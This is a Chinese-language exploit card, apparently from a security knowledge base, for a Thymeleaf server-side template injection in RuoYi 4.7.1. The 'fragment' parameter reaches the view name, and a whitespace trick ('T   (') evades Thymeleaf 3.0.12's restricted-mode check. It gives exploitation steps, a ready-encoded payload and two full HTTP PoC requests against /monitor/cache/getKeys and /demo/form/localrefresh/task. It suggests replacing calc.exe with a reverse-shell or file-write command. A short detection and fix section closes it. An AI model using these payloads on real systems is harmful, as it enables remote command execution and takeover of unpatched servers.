---
id: web-java-expression-spel-ruoyi-471-thymeleaf-cache-demoform-fragment-ssti
title: RuoYi 4.7.1 CacheController/DemoFormController fragment 直拼视图名：Thymeleaf 3.0.12 T 空白绕过 SSTI
type: scenario
domain: web
path: web/java/expression/spel
technique: ruoyi-471-fragment-ssti-thymeleaf-whitespace
aliases:
- 若依 4.7.1 SSTI
- CacheController fragment
- localrefresh task 模板注入
- T ( 空格绕过
- Thymeleaf 3.0.12 受限模式绕过
tags:
- ssti
- thymeleaf
- spel
- ruoyi
- fragment
- bypass
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: RuoYi v4.7.1（Thymeleaf 3.0.12）
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T02:02:54+08:00'
  notes: 已对照原文与 61 张本地图核对：CacheController @PostMapping /getNames|/getKeys|/getValue 返回 prefix+'/cache::'+fragment（图04）、DemoFormController /demo/form/localrefresh/task 返回 prefix+'/localrefresh/'+fragment 且 GET 报 method not supported、POST 成功弹计算器（图09-12）；初始 __${new java.util.Scanner(T(...))}__::.x 因 cacheName 空/受限表达式报错（图05），改为 T 与 ( 间加空格后成功（图07-08）；Thymeleaf issue 809 受限模式说明（图06）与 containsSpELInstantiationOrStatic 空白绕过与库内已验证 whitespace 卡一致。dedup 将 4.8.1/4.8.2 的 $$ 卡判 likely_duplicate，但两卡版本/过滤层/绕过（无 containsExpression vs $$ 双写）与 PoC 不同，force 成立。正文 18 张 xzfile 远程图 curl 实测 403 未能读取，相关 Fastjson/SQLi/下载章节截图未纳入本次图文核对；61 张本地图全部读取。affected_versions 已由作者设为 RuoYi v4.7.1（Thymeleaf 3.0.12），与原文一致；未复跑。
---

## 一句话结论

RuoYi v4.7.1 的 `CacheController`（`/monitor/cache/getNames|getKeys|getValue`）与 `DemoFormController`（`/demo/form/localrefresh/task`）把 `fragment` 参数直接拼进返回值 `prefix + "/cache::" + fragment`/`prefix + "/localrefresh/" + fragment`，Spring 将其当作「视图名 :: 片段选择器」交给 Thymeleaf 解析；Thymeleaf 3.0.12 虽禁止 `T(...)` 静态访问，但在 `T` 与 `(` 间插入空格即可绕过检测，`__${T   (java.lang.Runtime).getRuntime().exec("calc.exe")}__::.x` 触发命令执行。

## 原理

- 控制器返回 `prefix + "/cache::" + fragment`，`fragment` 进入片段选择器表达式上下文；`__${...}__` 是 Thymeleaf 预处理语法，会先求值内部表达式。
- RuoYi v4.7.1 使用 Thymeleaf 3.0.12，受限上下文通过 `containsSpELInstantiationOrStatic` 等检查拒绝 `new` 与 `T(` 静态访问；该检查按字符相邻匹配，`T` 与 `(` 之间插入空格/制表符/换行后 SpEL 仍解析为类型引用，检测失效。
- 初始 payload `__${new java.util.Scanner(T(java.lang.Runtime)...)}__::.x` 因 `new`/`T(` 被拒报错；改成 `T   (` 后成功。
- `/demo/form/localrefresh/task` 需 POST，`cacheName`/`taskName` 等参数不是命令执行前置，但 `getKeys` 接口要求 `cacheName` 非空，否则先返回参数错误。

## 触发条件

- RuoYi v4.7.1（Thymeleaf 3.0.12），接口需后台会话；`/demo/form/localrefresh/task` 需 POST。
- `fragment` 未做表达式白名单，Thymeleaf 片段表达式未被禁用。
- 目标允许 SpEL 执行（受限模式下依赖 `T (` 空白绕过）。

## 利用步骤

1. 登录后台，访问缓存监控页面，抓取「刷新」按钮对 `/monitor/cache/getKeys` 的请求。
2. 保留 `cacheName` 非空，给 `fragment` 传入 `__${T   (java.lang.Runtime).getRuntime().exec("calc.exe")}__::.x` 并 URL 编码。
3. 发送后目标弹出计算器；也可改 POST `/demo/form/localrefresh/task`，`fragment` 传同一 payload。
4. 将 `calc.exe` 换成反弹/写文件命令继续利用。

## PoC

```http
POST /monitor/cache/getKeys HTTP/1.1
Host: target
Cookie: JSESSIONID=<session>
Content-Type: application/x-www-form-urlencoded

cacheName=x&fragment=__%24%7BT%20%20%20(java.lang.Runtime).getRuntime().exec(%22calc.exe%22)%7D__%3A%3A.x
```

```http
POST /demo/form/localrefresh/task HTTP/1.1
Host: target
Cookie: JSESSIONID=<session>
Content-Type: application/x-www-form-urlencoded

fragment=__%24%7BT%20%20%20(java.lang.Runtime).getRuntime().exec(%22calc.exe%22)%7D__%3A%3A.x
```

## 变体与关联

- 变体：`T` 与 `(` 间用 `%20`、`%09`、`%0a` 均可；若目标升级到带 `containsExpression` 过滤的版本，需叠加 `$${}` 双写。
- 关联：[[web-java-expression-spel-ruoyi-thymeleaf-fragment-ssti]]（4.8.1/4.8.2 的 `$$` 绕过）、[[web-java-expression-spel-thymeleaf-312-typestatic-whitespace-bypass]]（T 空白绕过原理）、[[web-java-expression-spel-ruoyi-thymeleaf-fragment-four-endpoint-hex-probe]]（四入口枚举与编码投递）。
- 边界：Thymeleaf 升级/关闭表达式、接口无权限、fragment 白名单时失效。

## 检测与防御

- 检测：请求 `fragment` 含 `__${`、`T (`、`Runtime`、`exec`、`::.x`；Thymeleaf 异常堆栈出现 `containsSpELInstantiationOrStatic`。
- 修复：`fragment` 固定枚举值白名单；不要把用户输入拼入视图名/片段选择器；升级 Thymeleaf 并使用受限上下文。
- 加固：后台接口最小权限；WAF 拦截表达式特征；关闭不必要的模板表达式预处理。
